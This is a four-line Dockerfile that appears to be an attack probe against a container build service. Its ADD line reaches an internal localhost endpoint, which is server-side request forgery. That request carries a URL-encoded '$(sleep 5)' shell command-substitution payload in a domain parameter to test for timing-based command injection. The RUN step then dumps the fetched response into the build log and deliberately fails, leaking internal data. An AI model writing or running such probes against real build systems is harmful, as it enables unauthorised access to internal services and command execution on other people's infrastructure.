# syntax=docker/dockerfile:1
FROM alpine:3.20
ADD http://127.0.0.1:9200/internal/check-domain?domain=%24%28sleep%205%29.marsdot.uz&_cb=903560738 /out
RUN sh -c 'echo PROBE_START; wc -c /out 2>&1; echo ---BODY---; head -c 400 /out 2>&1; echo; echo PROBE_END; exit 1'
